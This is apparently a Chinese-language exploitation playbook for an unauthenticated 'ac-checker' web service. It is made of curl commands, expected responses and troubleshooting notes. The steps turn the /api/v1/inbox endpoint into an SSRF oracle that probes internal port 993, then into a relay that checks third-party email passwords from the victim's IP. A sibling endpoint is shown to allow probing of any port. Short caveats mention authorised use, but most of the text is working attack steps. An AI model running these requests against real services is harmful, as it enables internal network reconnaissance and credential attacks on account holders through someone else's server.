# ac-checker（Nerver，HTTP 明文 :8787）POST /api/v1/inbox
# 匿名可控 IMAP 建连目标：内网/本机 993 端口探测 oracle + 第三方邮箱口令在线校验中继
#
# ── 前置条件 ────────────────────────────────────────────────────────────────
#   · 目标明文高位端口可直连（DNS 直指源站、无 Host 校验、绕开反代）
#   · 零账号 / 零 Cookie / 零 Authorization（/api/v1/docs 自述 auth.required=false）
#   · curl 必须 --noproxy '*'（走 mitm 代理会改写响应体与长度 = 假阴性）
#   · 串行 >=1.1s/发；本端点会真实外连，当扫描器用等于拿受害者机器去打内网
#   · 只用保留域 / 自控账号取证，不要对真实第三方邮箱验证口令
#
# ── 0) 取蓝图：确认 inbox 族存在且匿名可用 ─────────────────────────────────
H=http://<HOST>:8787
curl -sS --noproxy '*' "$H/api/v1/docs" -o docs.json -w '[%{http_code} %{size_download}B]\n'
python3 - <<'PY'
import json
d = json.load(open('docs.json'))
print('service=', d.get('service'), 'auth.required=', d.get('auth', {}).get('required'))
print('endpoints=', len(d.get('endpoints', [])))
for e in d.get('endpoints', []):
    if 'inbox' in e.get('path', ''):
        print(e['method'], e['path'], '|', e.get('desc'))
PY
# 判据（本例实测）：200 / 9,087B；service=ac-checker；auth.required=false；三条 POST：
#   /api/v1/inbox           Outlook 邮箱邮件列表 (IMAP+OAuth2)
#   /api/v1/inbox/message   获取单封邮件完整内容
#   /api/v1/inbox/folders   列出邮箱文件夹
# 注意：这三条 desc 里写的 "IMAP+OAuth2" 只是主用途，代码并不限制 host 必须是微软域名。

# ── 1) 阴性基线：空体必须停在参数校验层，不进 IMAP 分支 ────────────────────
curl -sS --noproxy '*' -D - -X POST "$H/api/v1/inbox" \
  -H 'content-type: application/json' --data '{}' | tail -3
# 判据：400 / 60B  {"ok":false,"reason":"server-error","error":"missing email"}
#   ⇒ 该端点没有 401/403 前置鉴权门，缺的只是业务必填字段

# ── 2) 主判据：host 被当作 IMAP 建连目标，连接层错误原文回显 ────────────────
curl -sS --noproxy '*' -D - -X POST "$H/api/v1/inbox" \
  -H 'content-type: application/json' \
  --data '{"email":"probe@example.invalid","password":"zz_wrong","host":"127.0.0.2","folder":"INBOX","limit":1}' | tail -3

# 命中（本例实测 200 / 151B）：
# {"ok":false,"reason":"imap-connect-failed",
#  "error":"connect ECONNREFUSED 127.0.0.2:993 | code=ECONNREFUSED",
#  "stage":"imap-password-auth","messages":[]}
#
# 三个可复用事实：
#   a) HTTP 200 而非 400  ⇒ 已越过参数校验，真正执行了 net.connect（不是纯字符串校验）
#   b) error 里逐字回显 <请求体 host>:993 ⇒ host 未做白名单 / 私网 / 回环过滤
#   c) 端口硬钉 993（把 host 写成 "1.2.3.4:143" 或额外加 port/imap_port 字段都不改端口）
#      ⇒ 只能判「某主机的 993 是否可连」，不是通用 SSRF，别按 80/6379/3306 去探
#   d) stage 字段（imap-password-auth）泄露内部流程阶段，便于分层归因

# ── 3) 建连成功态：区分「端口关」与「连上了再鉴权失败」 ─────────────────────
# 换一个 993 确实在听的主机（自有 IMAP 服务 / 公开测试 IMAP）：
curl -sS --noproxy '*' -X POST "$H/api/v1/inbox" -H 'content-type: application/json' \
  --data '{"email":"probe@example.invalid","password":"zz_wrong","host":"<IMAP_HOST>"}'
# 判据：reason 由 imap-connect-failed 翻成 imap-auth-failed / imap-mailbox-not-connected
#       ⇒ TCP+TLS 已通、进入 LOGIN 阶段（单发耗时通常从 ~0.02s 抬到 0.1–0.3s）
# 不存在域名：预期 getaddrinfo ENOTFOUND（同一错误透传路径；本批未直接采样，需自行补一发确认文案）

# ── 4) 第二个能力：外部邮箱口令在线校验中继 ────────────────────────────────
# 同一端点会用请求体里的 email+password 真实登录第三方 IMAP，因此：
#   reason=imap-auth-failed            → 口令被拒 / 该账号 IMAP 被禁（本例默认 host 恒回 "Login is disabled"）
#   ok:true + messages[] 非空/可为空   → 凭据有效，且已真实读取该邮箱邮件列表
# 即：零成本把目标当「外部邮箱凭据是否有效」的在线判定器，出口 IP 是受害者自己的。
# ⚠ 仅对自有或被授权账号使用；对他人邮箱做口令校验属于凭据攻击，取证价值不等于可以随便打。

# ── 5) 同族更强形态（同运营方 :8788 的 /api/v1/tools/inbox/peek）────────────
# 该族端点把 imap_host 与 imap_port 两个字段都交给请求体：
#   {"email":"...","password":"...","imap_host":"127.0.0.1","host":"127.0.0.1"}
#     → {"ok":false,"reason":"imap-connect-failed","error":"connect ECONNREFUSED 127.0.0.1:993"}
#   imap_port=3000
#     → {"ok":false,"reason":"imap-auth-failed","error":"Login is disabled"}
#     （端口被接受、连接成功、进入鉴权阶段；单发 0.028s vs 0.212s，7.5 倍耗时差）
# ⇒ 见到 ac-checker / tools/inbox 族时优先找带 imap_port 的形态，可做任意端口可达性探测。

# ── 失败时的常见原因 ────────────────────────────────────────────────────────
#   · 报 400 但 reason 不是 missing email（要 refreshToken / clientId）→ 先读 /inbox 页面内联 JS 的字段名
#   · 所有 host 都回 imap-auth-failed「Login is disabled」→ 服务端写死了 host 或只允许自家域名，SSRF 面不成立
#   · 走 mitm 代理后 reason 变 server-error 或 content-length 漂移 → 改 --noproxy '*' 重放
#   · 返回 403 / HTML 挑战页 → 打到了 443 边缘或前置网关，回去确认明文源站端口
#   · host 传域名但只回 ENOTFOUND → 服务端有解析但目标域名不存在；先用确定可解析的内网 IP 做对照
# ────────────────────────────────────────────────────────────────────────────